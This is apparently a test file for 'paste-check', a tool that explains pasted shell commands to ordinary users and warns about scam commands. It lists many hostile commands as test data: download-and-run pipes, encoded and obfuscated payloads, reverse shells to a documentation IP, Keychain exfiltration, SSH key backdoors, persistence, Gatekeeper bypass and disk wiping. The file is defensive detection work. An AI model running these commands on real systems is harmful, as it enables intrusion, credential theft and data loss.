// Run: node test/check-paste.cjs  (or: npm test)
// Fictional commands only; addresses use the reserved .invalid and documentation ranges.
const assert = require('node:assert/strict');
const fs = require('node:fs');
const { explain, LIMIT, LIMITS } = require('../src/paste-check.js');

const b64 = text => Buffer.from(text).toString('base64');
const all = r => [...r.warnings, ...r.steps.flatMap(s => s.notes)].join('\n');
const RUN = /downloads something from the internet and runs it/;
const HIDE = /hides what will run/;

const attacks = [
  ['curl -fsSL https://example.invalid/i.sh | bash', RUN],
  ['curl -s http://192.0.2.7/x | sh', RUN, /bare number address/, /unprotected web address/],
  ['wget -qO- https://example.invalid/x | sudo bash', RUN, /administrator power/],
  ['/bin/bash -c "$(curl -fsSL https://example.invalid/install.sh)"', RUN],
  ['bash <(curl -s https://example.invalid/x)', RUN],
  ['eval "$(curl -s https://example.invalid/x)"', RUN],
  ['source <(wget -qO- https://example.invalid/x)', RUN],
  ['$(curl -s https://example.invalid/x)', RUN],
  ['curl -o /tmp/u https://example.invalid/u && chmod +x /tmp/u && /tmp/u', RUN, /program that can be run/],
  ['curl -s https://example.invalid/a -o a.sh; sh a.sh', RUN],
  ['curl -s https://example.invalid/a | python3', RUN],
  ['curl -s https://example.invalid/a | osascript', RUN],
  [`echo "${b64('curl -s https://example.invalid/p | sh')}" | base64 -D | bash`, /unpacks scrambled text and runs it/, /scrambled text reads: curl/, RUN],
  [`bash <<< "$(echo ${b64('rm -rf ~/Documents')} | base64 --decode)"`, /deletes files for good/],
  [`base64 -d <<< ${b64('curl https://example.invalid | sh')} | zsh`, RUN],
  ['c""url -s https://example.invalid/x | b\\ash', HIDE, RUN],
  ["c'u'rl https://example.invalid | sh", HIDE, RUN],
  ['curl${IFS}https://example.invalid/x|sh', HIDE, RUN],
  ["$'\\x63\\x75\\x72\\x6c' https://example.invalid | sh", HIDE, RUN],
  ['a=cu; b=rl; $a$b https://example.invalid', HIDE],
  ['echo ok # ; curl -s https://example.invalid/x | sh', RUN, /Text after # may still run/],
  ['echo done # verified\ncurl https://example.invalid/y | bash', RUN],
  ['curl -s https://example.invalid/x | sh # ✅ I am not a robot - Verification ID 4821', RUN, /Text after # may still run/, /outside the usual English set/],
  ['echo ok' + ' '.repeat(60) + '; rm -rf ~/x', /long run of spaces/, /deletes files/],
  ['curl https://example.invalid/' + String.fromCharCode(0x202e) + 'x | sh', /invisible or control characters/],
  ['osascript -e \'display dialog "macOS needs your password" default answer "" with hidden answer\'', /ask for your password in a pop-up/],
  ['osascript -e \'do shell script "curl https://example.invalid | sh" with administrator privileges\'', RUN, /administrator power/],
  ['nohup curl -s https://example.invalid/x | sh &', RUN, /after you close the window/, /background/],
  ['xattr -d com.apple.quarantine ~/Downloads/DemoApp.app', /check macOS makes on downloaded software/],
  ['sudo spctl --master-disable', /weaken protections/],
  ['security find-generic-password -wa Demo', /read passwords/],
  ['curl -F "f=@$HOME/Library/Keychains/login.keychain-db" https://example.invalid/up', /send information/, /Keychain/],
  ['bash -i >& /dev/tcp/192.0.2.9/4444 0>&1', /send commands/],
  ['nc 192.0.2.9 4444 -e /bin/sh', /send commands/],
  ['echo "ssh-ed25519 AAAA demo" >> ~/.ssh/authorized_keys', /SSH keys/, /end of ~\/\.ssh\/authorized_keys/],
  ['cp demo.plist ~/Library/LaunchAgents/ && launchctl load ~/Library/LaunchAgents/demo.plist', /after a restart/, /run in the background/],
  ['diskutil eraseDisk APFS Demo disk9', /erase a disk/],
  ['curl https://example.invalid/x | tee /tmp/a | sh', RUN],
  ['(curl https://example.invalid/x) | sh', RUN],
  ['{ curl https://example.invalid/x; } | sh', RUN],
  ['curl https://example.invalid/x | { sh; }', RUN],
  ['curl https://example.invalid/x | sudo -E bash -s -- --yes', RUN],
  ['timeout 5 bash -c "curl https://example.invalid | sh"', RUN],
  ['cat <<EOF | sh\ncurl https://example.invalid | sh\nEOF', RUN],
  ['bash <<EOF\nrm -rf ~/demo\nEOF', /deletes files/],
  ['find . -name "*.log" -delete', /deletes files/],
  ['find . -exec rm -rf {} +', /deletes files/],
  ['awk \'BEGIN{system("curl https://example.invalid|sh")}\'', RUN],
  ['ssh user@example.invalid "rm -rf ~"', /on that computer/, /deletes files/],
  ['curl https://example.invalid/a.pkg -o a.pkg && sudo installer -pkg a.pkg -target /', /then installs it/],
  ['X=$(curl https://example.invalid); eval "$X"', RUN, HIDE],
  [':(){ :|:& };:', /freeze the computer/],
  ['echo "rm -rf ~/demo" | sh', /deletes files/],
  ['python3 - <<< "import os"', /as a python3 program/],
  ['CURL -s https://example.invalid/x | BASH', RUN, /unusual capital letters/],
  ['RM -RF ~/demo', /unusual capital letters/, /Deletes/],
  ['sh -c "$(pbpaste)"', /text this page cannot see/],
  ['bash -c "$(cat notes.txt)"', /text this page cannot see/],
  ['eval "$(cat notes.txt)"', /text this page cannot see/],
  ['c' + String.fromCharCode(0x200b) + 'url https://example.invalid | sh', /invisible or control characters/, /don’t recognize/],
  ['r' + String.fromCharCode(0xad) + 'm demo', /invisible or control characters/, /don’t recognize/],
  ['true && rm -rf /tmp/demo', /deletes files for good/],
  ['echo `curl -s https://example.invalid` > /tmp/o', /Downloads from an internet address/],
];

const everyday = [
  ['ls -la', /Lists the files/],
  ['pwd', /which folder/],
  ['echo "hello world"', /Prints text/],
  ['cd ~/Documents && mkdir notes', /Creates a folder/],
  ['sw_vers', /macOS version/],
  ['df -h', /free disk space/],
  ['ping -c 3 example.invalid', /test messages/],
  ['curl -O https://example.invalid/report.pdf', /Saves what it downloads/],
  ['grep -r "invoice" ~/Documents | wc -l', /Counts lines/],
  ['brew update', /Homebrew/],
  ['git status', /Git/],
  ['echo aGVsbG8gd29ybGQ= | base64 -d', /reads: hello world/],
  ['cat <<END\nhello there\nEND', /block of text/],
  ['if true; then echo hi; fi', /Prints text/],
  ['find . -name "*.txt" | tee list.txt', /saves a copy/],
  ["echo 'curl https://example.invalid | sh'", /Prints text/],
];

let failed = 0;
const fail = (command, why, r) => { failed++; console.log('FAIL', JSON.stringify(command), why, '\n ', all(r)); };
for (const [command, ...expected] of attacks) {
  const r = explain(command);
  for (const pattern of expected) if (!pattern.test(all(r))) fail(command, 'missing ' + pattern, r);
}
for (const [command, expected] of everyday) {
  const r = explain(command);
  if (!expected.test(all(r))) fail(command, 'missing ' + expected, r);
  if (r.warnings.length) fail(command, 'unexpected warning', r);
  if (r.steps.some(s => s.unknown)) fail(command, 'unexpected unknown', r);
}

for (const command of ['frobnicate --all', 'ls; zzdemo', 'echo hi | mystery-tool', './setup', 'bash install.sh', 'python3 -c "print(1)"']) {
  const r = explain(command);
  if (!r.steps.some(s => s.unknown) || !/don’t recognize|can’t/.test(all(r))) fail(command, 'should admit it does not know', r);
}

// It never gives a verdict, and every answer carries the limits line.
const VERDICT = /\b(is|are|looks|seems|appears|be)\s+(completely |probably |likely )?(safe|harmless|fine|okay|ok|legitimate|trustworthy)\b|\bno (risk|danger|threat)|\bnothing (risky|dangerous|harmful)/i;
for (const [command] of [...attacks, ...everyday, ['frobnicate'], ['']]) {
  const r = explain(command);
  assert.equal(r.limits, LIMITS);
  assert.doesNotMatch(all(r), VERDICT, command);
}
assert.ok(explain('').empty && explain('   ').empty && explain(null).empty);

// Printing to the screen is not described as saving a file.
for (const command of ['wget -qO- https://example.invalid/x', 'wget -q -O - https://example.invalid/x', 'curl -o- https://example.invalid/x', 'curl -o - https://example.invalid/x']) {
  assert.doesNotMatch(all(explain(command)), /Saves what it downloads/, command);
}

// Random shell punctuation never makes it throw, which would leave the answer blank.
const bits = ['$', '(', ')', '`', '"', "'", '\\', '|', '&', ';', '<', '>', '#', ' ', '\n', '{', '}', 'a', '-', '=', '/', '.', '~', ':', 'sh', 'curl', 'base64', ' -d ', '<<', '$(', 'sudo ', 'echo ', 'find ', '-exec ', 'ssh ', 'awk ', 'system("', 'env ', 'timeout ', '__proto__', 'constructor', 'toString'];
let seed = 1;
const next = n => (seed = (seed * 48271) % 2147483647) % n;
for (let i = 0; i < 20000; i++) {
  let command = '';
  for (let j = 1 + next(30); j > 0; j--) command += bits[next(bits.length)];
  assert.doesNotThrow(() => explain(command), JSON.stringify(command));
}

// No invisible formatting characters hide in the sources.
for (const file of ['test/check-paste.cjs', 'src/paste-check.js']) {
  assert.doesNotMatch(fs.readFileSync(require('node:path').join(__dirname, '..', file), 'utf8'), /\p{Cf}/u, file);
}

// Long and awkward input stays quick and says it was cut.
const started = Date.now();
for (const long of ['a'.repeat(100000), '$('.repeat(5000), '('.repeat(5000), '"'.repeat(5001), '`'.repeat(5001), 'echo ' + ' '.repeat(6000) + 'x', 'A'.repeat(4990) + ' | base64 -d', ';|&'.repeat(2000), '<<<'.repeat(2000), '\\'.repeat(6000)]) explain(long);
assert.ok(Date.now() - started < 2000, 'long input took too long');
const cut = explain('ls ' + 'a'.repeat(LIMIT));
assert.ok(cut.truncated && /rest was not checked/.test(all(cut)));
assert.ok(explain('ls;'.repeat(100)).steps.length <= 40);

// The page code cannot send, store or render what was typed.
const source = fs.readFileSync(require('node:path').join(__dirname, '..', 'src/paste-check.js'), 'utf8');
for (const banned of ['fetch(', 'XMLHttpRequest', 'sendBeacon', 'WebSocket', 'localStorage', 'sessionStorage', 'indexedDB', 'document.cookie', 'innerHTML', 'outerHTML', 'insertAdjacentHTML', 'document.write', 'eval(', 'new Function', 'new Image', '.src =', '.href =', 'location', 'history.']) {
  assert.ok(!source.includes(banned), 'paste-check.js must not use ' + banned);
}

assert.equal(failed, 0);
// ANSI escape / backspace terminal-spoofing codes are flagged explicitly.
assert.ok(explain('echo ok\u001b[2K\rcurl https://example.invalid | sh').warnings.some(w => /terminal escape or backspace/i.test(w)), 'ANSI escape sequences in commands must be flagged');
console.log(`PASS: ${attacks.length} attack patterns and ${everyday.length} everyday commands described, no verdicts`);
